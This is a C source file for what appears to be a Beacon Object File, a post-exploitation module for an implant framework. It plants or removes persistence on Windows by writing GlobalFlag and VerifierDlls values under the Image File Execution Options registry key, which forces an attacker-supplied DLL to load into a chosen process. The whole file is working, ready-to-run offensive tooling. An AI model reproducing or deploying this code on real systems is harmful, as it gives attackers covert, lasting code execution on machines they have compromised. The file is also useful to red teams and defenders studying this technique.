#include <windows.h>
#include "beacon.h"

/* ------------------------------------------------------------------ */
/* DFR imports                                                        */
/* ------------------------------------------------------------------ */

DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegCreateKeyExW(HKEY, LPCWSTR, DWORD, LPWSTR, DWORD, REGSAM, LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegSetValueExW(HKEY, LPCWSTR, DWORD, DWORD, const BYTE*, DWORD);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegDeleteValueW(HKEY, LPCWSTR);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegCloseKey(HKEY);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegDeleteKeyW(HKEY, LPCWSTR);
DECLSPEC_IMPORT LONG WINAPI ADVAPI32$RegQueryInfoKeyW(HKEY, LPWSTR, LPDWORD, LPDWORD, LPDWORD, LPDWORD, LPDWORD, LPDWORD, LPDWORD, LPDWORD, LPDWORD, void*);

/* ------------------------------------------------------------------ */
/* String helpers (DFR)                                               */
/* ------------------------------------------------------------------ */

DECLSPEC_IMPORT int   WINAPI MSVCRT$swprintf(wchar_t*, const wchar_t*, ...);
DECLSPEC_IMPORT void* WINAPI MSVCRT$memset(void*, int, size_t);

/* ------------------------------------------------------------------ */
/* Constants                                                          */
/* ------------------------------------------------------------------ */

#define ACTION_CREATE 0
#define ACTION_REMOVE 1

/* FLG_APPLICATION_VERIFIER */
#define GFLAG_APP_VERIFIER 0x100

static const wchar_t IFEO_BASE[] = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options";

/* ------------------------------------------------------------------ */
/* Entry point                                                        */
/* ------------------------------------------------------------------ */

void go(char* args, int len) {
    datap parser;
    int action;
    wchar_t* targetProc = NULL;
    wchar_t* dllPath    = NULL;
    int targetProcLen = 0;
    int dllPathLen    = 0;

    HKEY hKey = NULL;
    LONG status;
    DWORD disposition;
    wchar_t subkeyPath[512];

    BeaconDataParse(&parser, args, len);
    action     = BeaconDataInt(&parser);
    targetProc = (wchar_t*)BeaconDataExtract(&parser, &targetProcLen);
    dllPath    = (wchar_t*)BeaconDataExtract(&parser, &dllPathLen);

    /* Validate arguments */
    if (!targetProc || targetProcLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Usage: verifierdll <action:0=create,1=remove> <target_process> [dll_path]");
        return;
    }

    if (action == ACTION_CREATE && (!dllPath || dllPathLen <= 1)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Create action requires a DLL path");
        return;
    }

    /* Build the full IFEO subkey path */
    MSVCRT$memset(subkeyPath, 0, sizeof(subkeyPath));
    MSVCRT$swprintf(subkeyPath, L"%s\\%s", IFEO_BASE, targetProc);

    if (action == ACTION_CREATE) {
        /* Create/open the IFEO key for the target process */
        status = ADVAPI32$RegCreateKeyExW(
            HKEY_LOCAL_MACHINE,
            subkeyPath,
            0,
            NULL,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            NULL,
            &hKey,
            &disposition
        );
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create/open HKLM\\%S: %d", subkeyPath, status);
            return;
        }

        /* Set GlobalFlag = 0x100 (FLG_APPLICATION_VERIFIER) */
        DWORD globalFlag = GFLAG_APP_VERIFIER;
        status = ADVAPI32$RegSetValueExW(hKey, L"GlobalFlag", 0, REG_DWORD,
                                          (const BYTE*)&globalFlag, sizeof(DWORD));
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to set GlobalFlag: %d", status);
            ADVAPI32$RegCloseKey(hKey);
            return;
        }

        /* Set VerifierDlls = <dll_path> */
        DWORD cbData = (DWORD)((dllPathLen) & ~1);
        status = ADVAPI32$RegSetValueExW(hKey, L"VerifierDlls", 0, REG_SZ,
                                          (const BYTE*)dllPath, cbData);
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to set VerifierDlls: %d", status);
            ADVAPI32$RegCloseKey(hKey);
            return;
        }

        ADVAPI32$RegCloseKey(hKey);

        BeaconPrintf(CALLBACK_OUTPUT, "[+] VerifierDlls persistence created:");
        BeaconPrintf(CALLBACK_OUTPUT, "    Target : %S", targetProc);
        BeaconPrintf(CALLBACK_OUTPUT, "    Key    : HKLM\\%S", subkeyPath);
        BeaconPrintf(CALLBACK_OUTPUT, "    GlobalFlag  = 0x%x", GFLAG_APP_VERIFIER);
        BeaconPrintf(CALLBACK_OUTPUT, "    VerifierDlls = %S", dllPath);

    } else if (action == ACTION_REMOVE) {
        /* Open the IFEO key for the target process */
        status = ADVAPI32$RegCreateKeyExW(
            HKEY_LOCAL_MACHINE,
            subkeyPath,
            0,
            NULL,
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE | KEY_QUERY_VALUE,
            NULL,
            &hKey,
            &disposition
        );
        if (status != ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to open HKLM\\%S: %d", subkeyPath, status);
            return;
        }

        /* Delete VerifierDlls value */
        status = ADVAPI32$RegDeleteValueW(hKey, L"VerifierDlls");
        if (status != ERROR_SUCCESS && status != ERROR_FILE_NOT_FOUND) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to delete VerifierDlls: %d", status);
        }

        /* Delete GlobalFlag value */
        status = ADVAPI32$RegDeleteValueW(hKey, L"GlobalFlag");
        if (status != ERROR_SUCCESS && status != ERROR_FILE_NOT_FOUND) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Failed to delete GlobalFlag: %d", status);
        }

        ADVAPI32$RegCloseKey(hKey);
        hKey = NULL;

        /* Try to delete the key if it is now empty */
        ADVAPI32$RegDeleteKeyW(HKEY_LOCAL_MACHINE, subkeyPath);
        /* Ignore failure — key may still have other values or subkeys */

        BeaconPrintf(CALLBACK_OUTPUT, "[+] VerifierDlls persistence removed for %S", targetProc);

    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid action: %d (use 0=create, 1=remove)", action);
    }
}
